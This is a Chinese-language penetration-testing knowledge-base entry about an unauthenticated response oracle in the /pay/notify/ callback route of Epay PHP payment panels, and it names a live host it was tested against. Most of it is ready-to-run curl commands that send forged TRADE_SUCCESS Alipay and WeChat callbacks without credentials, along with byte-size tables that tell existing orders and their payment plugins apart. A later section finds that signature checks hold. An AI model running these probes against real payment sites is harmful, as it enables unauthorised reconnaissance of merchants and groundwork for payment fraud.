# Epay /pay/notify/{trade_no}/ 零鉴权三态 oracle：订单存在性 + 支付插件绑定

实测：fe.i6ls.com（Epay/彩虹易支付 PHP 面板），2026-11-12，task#218。
与 kb#28214（/pay/return/、/pay/pay/、/pay/submit/ 订单存在性 oracle）互补：那条明确记录
「对 /pay/notify/ 活体请求 0 发、验签未测」；本条首次把生产回调路由的三态响应打出来，
并多出「插件绑定」一维。

## 1. 前置条件
- 目标为 Epay 系 PHP 面板，生产回调路由 `/pay/notify/{trade_no}/` 对外可达。
- 一个 19 位单号候选（`yyyyMMddHHmmss` + 5 位序列）；做负控需要一个格式合法但肯定不存在的单号
  （如 `2099123123595999999`）。**不需要**知道真实单号即可验证路由与分叉。
- 零账号 / 零 Cookie / 零 Authorization / 零签名。
- `curl -sk --noproxy '*' --path-as-is` 直连；串行 ≥3s；只做点值抽样。
- 先标本站自定义 404 基线（本族未部署路径常回 200 定制页，状态码恒 200，不可作判据）。

## 2. 三态判据（同一 URL，靠 字节数 + Content-Type + 文案 三重可分）

| 状态 | 响应 | 语义 |
|---|---|---|
| 单不存在 | 200 / 1869B / text/html /「该订单号不存在，请返回来源地重新发起请求！」 | 订单查库未命中（与该站 `/pay/return/` 的 1869B 兜底页同一页面） |
| 存在 + 绑 alipay 插件 | 200 / **4B** / text/plain / `fail` | alipay 插件读 `$_POST`，验签失败即 `echo 'fail'` |
| 存在 + 绑 wxpay 插件 | 200 / **109B** / text/xml / `<xml><return_code><![CDATA[FAIL]]></return_code><return_msg><![CDATA[签名校验失败]]></return_msg></xml>` | wxpay 插件走 XML 验签 |

> 源材料的 md5 部分被脱敏标记截断（形如 `4bf8a9a7…82<REDACTED>a6`），不要把 md5 当唯一判据；
> 以「字节数 + Content-Type + 文案」为准，跨站时重新标定本机字节数。

## 3. 复现

```bash
H='https://<epay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sk -m 20 --path-as-is -A "$UA")
TN='<已知存在的一张单>'
FAKE='2099123123595999999'      # 格式合法、肯定不存在

# 0) 负控：不存在 → 200/1869B「该订单号不存在」
curl "${C[@]}" -X POST "$H/pay/notify/$FAKE/" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "trade_status=TRADE_SUCCESS&out_trade_no=$FAKE&total_amount=1.00&trade_no=zzqprobe&sign_type=RSA2"

# 1) 存在单 + form 体 → 200/4B `fail`（= 该单绑 alipay 插件）
curl "${C[@]}" -X POST "$H/pay/notify/$TN/" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "trade_status=TRADE_SUCCESS&out_trade_no=$TN&total_amount=1.00&trade_no=zzqprobe&sign_type=RSA2"

# 2) 同一张单 + XML 微信体 → 仍 4B `fail`（证明分发看订单绑定的插件，不看请求体格式）
curl "${C[@]}" -X POST "$H/pay/notify/$TN/" -H 'Content-Type: text/xml' \
  --data "<xml><return_code>SUCCESS</return_code><result_code>SUCCESS</result_code><out_trade_no>$TN</out_trade_no><total_fee>100</total_fee><transaction_id>42000021720261112QA6250001</transaction_id><sign><REDACTED></sign></xml>"

# 3) 另一张已知存在、绑 wxpay 的单 + 同一份 XML 体 → 200/109B「签名校验失败」
#    ← 这一步是分支归属的决定性对照：同体不同单 → 不同响应
```

## 4. 判读

- **4B `fail` vs 109B「签名校验失败」的差异只可能来自订单的 channel→plugin**：
  把同一份 XML 微信体作用在两张已知存在的单上，返回完全不同 ⇒ 与 Content-Type / 请求体无关。
- 因此该 oracle 比单纯的订单存在性**多泄露一维「绑定哪个支付插件」**：
  可匿名筛出绑 alipay 的订单（即走支付宝回调链、可继续测 RSA2 验签实现的那批）。
- **必须先打伪单号**：排除「任何单号都回 fail」的假阴性；三态响应都要拿到才算判读成立。
- 定级 low：需先有候选单号，只泄露存在性与插件归属，不泄露金额 / 买家 / 密钥。

## 5. 验签强度（阴性，不可伪造 —— 不要据此声称可改单）

- alipay 分支：**缺 sign** 与**伪造 32×'A' 的 RSA2 sign** 恒回同一 4B `fail`（逐字节同响应）。
- 与离线源码判据一致：`alipay_plugin.php` 中 `check($_POST)` 为 false 即 `echo 'fail'`；
  `AopClient` 缺 sign 直接 false、验签结果严格 `=== 1`。
- ⇒ **无 fail-open**；伪造 TRADE_SUCCESS 不会推进订单。本节是阴性结论，写进报告时应标注「不可利用」。

## 6. 零跃迁证明（每发后回读，防止误判）

```bash
curl "${C[@]}" "$H/payment/check_status?trade_no=$TN"   # 恒 200/29B {"code":-1,"msg":"未付款"}
curl "${C[@]}" "$H/paypage/success?trade_no=$TN"        # 恒 200/1325B「订单未完成支付」
```
- 全程未领取下发物、未查兑换凭证、未结算；只读回读两次即可证明状态未变。

## 7. 常见假阴性 / 坑

1. **走平台 mitm 代理**：该族常 TLS EOF 或响应被改写 ⇒ 必须 `--noproxy '*'` 直连。
2. **用真实单做负控**：会得到 4B / 109B，误判「接口没查库 / 任何单号都回 fail」。必须先打肯定是伪的单号。
3. **单号位数/格式不对**：可能落回格式校验分支，出现第三种文案，误判「无分叉」。19 位纯数字。
4. **把 4B `fail` 当「回调可用」**：它是验签失败，不是受理；只有 200 状态码没有意义（三态都是 200）。
5. **只看 md5**：CDN/WAF 可能注入每响应唯一参数（如 Cloudflare `__CF$cv$params`），md5 不稳定。
6. **与 kb#28214 混淆**：`/pay/return/`、`/pay/pay/`、`/pay/submit/` 是另外三个端点、另外的响应形态；
   `/pay/notify/` 的插件绑定维度只在本条。同一面板可能同时存在多条。